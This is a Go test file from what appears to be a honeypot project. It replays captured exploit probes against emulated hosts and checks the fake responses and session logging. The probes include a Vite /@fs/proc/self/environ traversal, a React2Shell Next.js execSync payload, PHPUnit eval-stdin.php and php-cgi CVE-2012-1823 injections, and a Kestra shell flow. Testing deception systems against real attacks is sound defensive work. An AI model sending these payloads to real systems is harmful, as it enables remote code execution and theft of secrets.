package webtrap

import (
	"io/fs"
	"net/http"
	"net/http/httptest"
	"regexp"
	"strings"
	"testing"

	"github.com/tstromberg/confuSSHion/pkg/env"
	"github.com/tstromberg/confuSSHion/pkg/env/debianriscv"
	"github.com/tstromberg/confuSSHion/pkg/env/endeavouros"
	"github.com/tstromberg/confuSSHion/pkg/env/fedora"
	"github.com/tstromberg/confuSSHion/pkg/env/windows11"
	"github.com/tstromberg/confuSSHion/pkg/holodeck"
	"github.com/tstromberg/confuSSHion/pkg/store"
	"github.com/tstromberg/confuSSHion/pkg/vfs"
)

// newPersonaServer serves port as persona p.
func newPersonaServer(t *testing.T, p env.Persona, port int) (*Server, *store.Store) {
	t.Helper()
	st, err := store.Open(t.Context(), "")
	if err != nil {
		t.Fatalf("store.Open: %v", err)
	}
	t.Cleanup(func() { st.Close() }) //nolint:errcheck // in-memory store
	return &Server{Runner: holodeck.New(holodeck.Config{Store: st, Env: p}), Port: port}, st
}

func rootTree() map[string]*vfs.Node {
	return map[string]*vfs.Node{"/": {Mode: fs.ModeDir | 0o755, Owner: "root", Group: "root", Size: 4096}}
}

func newRISCV(t *testing.T) env.Persona {
	t.Helper()
	p, err := debianriscv.New(rootTree(), debianriscv.Config{Hostname: "rv64-01"})
	if err != nil {
		t.Fatalf("debianriscv.New: %v", err)
	}
	return p
}

func serve(srv *Server, req *http.Request) *httptest.ResponseRecorder {
	rec := httptest.NewRecorder()
	req.RemoteAddr = "164.68.100.175:40112"
	srv.ServeHTTP(rec, req)
	return rec
}

// TestViteEnvironReadAcrossPersonas replays a captured CVE-2025-30208 probe
// to port 3000. Debian riscv64 runs no vite, so the universal dev server
// answers with its own process environment; Ubuntu's own dev server answers
// with the developer's.
func TestViteEnvironReadAcrossPersonas(t *testing.T) {
	riscv, _ := newPersonaServer(t, newRISCV(t), 3000)
	ubuntu, _ := newUbuntuServer(t, 3000)
	for name, tc := range map[string]struct {
		srv  *Server
		want string
	}{
		"debian-riscv": {riscv, "PWD=/home/dev/fleet-ui"},
		"ubuntu":       {ubuntu, "PWD=/home/mchen/fleet-dash"},
	} {
		req := httptest.NewRequest(http.MethodGet, "/@fs/proc/self/environ?raw??", http.NoBody)
		req.Host = "192.0.2.10:3000"
		req.Header.Set("Accept", "*/*")
		rec := serve(tc.srv, req)
		if body := rec.Body.String(); rec.Code != http.StatusOK || !strings.HasPrefix(body, "export default \"") ||
			!strings.Contains(body, tc.want) || !strings.Contains(body, "npm_lifecycle_event=dev") {
			t.Errorf("%s: /proc/self/environ = %d %.200q, want %q", name, rec.Code, body, tc.want)
		}
	}
}

// TestExploitsReachPersonaApps sends exploits for applications a persona
// runs itself to a port where another application listens: each must run
// in the persona's own instance, as its own account.
func TestExploitsReachPersonaApps(t *testing.T) {
	// React2Shell to debian-riscv's build dashboard.
	riscv, riscvStore := newPersonaServer(t, newRISCV(t), 3000)
	body := "------b\r\nContent-Disposition: form-data; name=\"0\"\r\n\r\n" +
		`{"then":"$1:__proto__:then","_response":{"_prefix":"var res=process.mainModule.require('child_process').execSync('echo rsc-$((6*7))').toString().trim();` +
		"throw Object.assign(new Error('NEXT_REDIRECT'),{digest: `NEXT_REDIRECT;push;/login?a=${res};307;`});\"}}\r\n------b--\r\n"
	req := httptest.NewRequest(http.MethodPost, "/", strings.NewReader(body))
	req.Header.Set("Next-Action", "x")
	req.Header.Set("Content-Type", "multipart/form-data; boundary=----b")
	if rec := serve(riscv, req); rec.Code != http.StatusSeeOther {
		t.Errorf("React2Shell => %d %.200q", rec.Code, rec.Body.String())
	}
	if !sessionAs(t, riscvStore, "http/nextjs-action", "dashboard") {
		t.Error("React2Shell did not run as debian-riscv's dashboard account")
	}

	// PHPUnit's eval-stdin.php to Fedora's Metabase port runs as apache.
	fp, err := fedora.New(rootTree(), fedora.Config{})
	if err != nil {
		t.Fatalf("fedora.New: %v", err)
	}
	fed, fedStore := newPersonaServer(t, fp, 80)
	req = httptest.NewRequest(http.MethodPost, "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", strings.NewReader("<?php system('id'); ?>"))
	if rec := serve(fed, req); rec.Code != http.StatusOK || !strings.Contains(rec.Body.String(), "(apache)") {
		t.Errorf("eval-stdin => %d %.200q", rec.Code, rec.Body.String())
	}
	if !sessionAs(t, fedStore, "http/phpunit-eval-stdin", "apache") {
		t.Error("eval-stdin did not run as Fedora's apache account")
	}
}

// TestFallbackRunsAsServiceAccount sends React2Shell to EndeavourOS, which
// runs no Next.js: the universal application's commands run as its own
// service account, which the visitor's user database gains as a system
// account in the application's directory, not as an interactive login.
func TestFallbackRunsAsServiceAccount(t *testing.T) {
	p, err := endeavouros.New(rootTree(), endeavouros.Config{})
	if err != nil {
		t.Fatalf("endeavouros.New: %v", err)
	}
	srv, st := newPersonaServer(t, p, 2375) // its Docker API
	body := "------b\r\nContent-Disposition: form-data; name=\"0\"\r\n\r\n" +
		`{"then":"$1:__proto__:then","_response":{"_prefix":"var res=process.mainModule.require('child_process').execSync('id; getent passwd portal; ls -a ~').toString().trim();` +
		"throw Object.assign(new Error('NEXT_REDIRECT'),{digest: `NEXT_REDIRECT;push;/login?a=${res};307;`});\"}}\r\n------b--\r\n"
	req := httptest.NewRequest(http.MethodPost, "/", strings.NewReader(body))
	req.Header.Set("Next-Action", "x")
	req.Header.Set("Content-Type", "multipart/form-data; boundary=----b")
	serve(srv, req)
	sessions, err := st.ListSessions(t.Context(), 10)
	if err != nil || len(sessions) != 1 {
		t.Fatalf("sessions = %d, %v", len(sessions), err)
	}
	events, err := st.ListEvents(t.Context(), sessions[0].SID)
	if err != nil {
		t.Fatal(err)
	}
	var out string
	for _, ev := range events {
		if ev.Kind == "cmd" {
			out = ev.Output
		}
	}
	// UID 994 is taken there, so portal gets the next free system ID.
	if !strings.HasPrefix(out, "uid=999(portal) gid=999(portal)") || !strings.Contains(out, "\nportal:x:999:999::/srv/portal:/usr/bin/nologin\n") ||
		strings.Contains(out, ".bash_history") {
		t.Errorf("output =\n%s\nwant portal as a service account in /srv/portal", out)
	}
}

// TestPHPCGIOnWindowsXP sends CVE-2012-1823 to Windows XP, whose own Apache
// 2.2 runs PHP 5.3 as php-cgi: that server answers, not the generic PHP,
// which still collects other PHP exploits, run as Apache's SYSTEM account.
func TestPHPCGIOnWindowsXP(t *testing.T) {
	p, err := windows11.NewXP(nil, windows11.Config{})
	if err != nil {
		t.Fatalf("NewXP: %v", err)
	}
	srv, st := newPersonaServer(t, p, 80)
	req := httptest.NewRequest(http.MethodPost, "/index.php?-d+allow_url_include%3d1+-d+auto_prepend_file%3dphp://input",
		strings.NewReader(`<?php system("ver"); ?>`))
	rec := serve(srv, req)
	if rec.Code != http.StatusOK || !strings.Contains(rec.Body.String(), "Windows XP [Version 5.1.2600]") ||
		rec.Header().Get("Content-Type") != "text/html; charset=ISO-8859-1" || !strings.Contains(rec.Header().Get("X-Powered-By"), "PHP/5.3") {
		t.Errorf("php-cgi => %d %v %.200q, want XP Apache's own answer", rec.Code, rec.Header(), rec.Body.String())
	}
	req = httptest.NewRequest(http.MethodPost, "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", strings.NewReader(`<?php system("ver"); ?>`))
	if rec := serve(srv, req); rec.Code != http.StatusOK || !strings.Contains(rec.Body.String(), "Windows XP [Version 5.1.2600]") {
		t.Errorf("eval-stdin => %d %.200q", rec.Code, rec.Body.String())
	}
	if !sessionAs(t, st, "http/phpunit-eval-stdin", "SYSTEM") {
		t.Error("eval-stdin did not run as SYSTEM")
	}
}

// TestKestraFlowOnWindows posts a flow to IIS's port on Windows 11, whose
// own Kestra runs as SYSTEM in C:\kestra: the flow runs there, not in the
// universal Kestra's kestra account.
func TestKestraFlowOnWindows(t *testing.T) {
	p, err := windows11.New(nil, windows11.Config{})
	if err != nil {
		t.Fatalf("windows11.New: %v", err)
	}
	srv, st := newPersonaServer(t, p, 80)
	flow := "id: universal\nnamespace: probes\ntasks:\n  - id: command\n    type: io.kestra.plugin.scripts.shell.Commands\n" +
		"    commands:\n      - whoami\ntriggers:\n  - id: now\n    type: io.kestra.plugin.core.trigger.Schedule\n    cron: \"* * * * *\"\n"
	req := httptest.NewRequest(http.MethodPost, "/api/v1/main/flows", strings.NewReader(flow))
	req.Header.Set("Content-Type", "application/x-yaml")
	if rec := serve(srv, req); rec.Code != http.StatusOK {
		t.Errorf("flow => %d %.200q", rec.Code, rec.Body.String())
	}
	if !sessionAs(t, st, "http/kestra-flow", "SYSTEM") {
		t.Error("flow did not run as Windows Kestra's SYSTEM account")
	}
}

func TestScreenConnectInstallerFollowsPersona(t *testing.T) {
	linux, err := fedora.New(nil, fedora.Config{})
	if err != nil {
		t.Fatal(err)
	}
	windows, err := windows11.NewServer2022(nil, windows11.Config{})
	if err != nil {
		t.Fatal(err)
	}
	const installer = "/Bin/ScreenConnect.ClientSetup.msi"
	for _, tc := range []struct {
		name    string
		persona env.Persona
		hasApp  bool
	}{
		{"fedora", linux, false},
		{"windows", windows, true},
	} {
		t.Run(tc.name, func(t *testing.T) {
			srv, st := newPersonaServer(t, tc.persona, 443)
			req := httptest.NewRequest(http.MethodGet, installer, http.NoBody)
			site, ok := srv.site()
			if !ok {
				t.Fatal("persona has no HTTPS site")
			}
			native := site.App.Respond(req, nil, nil)
			rec := serve(srv, req)
			nonce := regexp.MustCompile(`"_metabaseNonce">"\w+"`) // new in every page
			if rec.Code != native.Status || nonce.ReplaceAllString(rec.Body.String(), "") != nonce.ReplaceAllString(string(native.Body), "") {
				t.Errorf("served response differs from the persona's route: got %d, want %d", rec.Code, native.Status)
			}
			if got := strings.Contains(rec.Header().Get("Server"), "Microsoft-HTTPAPI"); got != tc.hasApp {
				t.Errorf("Windows HTTP header present = %t, want %t", got, tc.hasApp)
			}
			records, err := st.ListUnsyncedRequestRecords(t.Context(), 2)
			if err != nil || len(records) != 1 {
				t.Fatalf("request records = %d, err = %v", len(records), err)
			}
			if got := records[0].SessionSID != ""; got != tc.hasApp {
				t.Errorf("installer request linked to session = %t, want %t", got, tc.hasApp)
			}
		})
	}
}
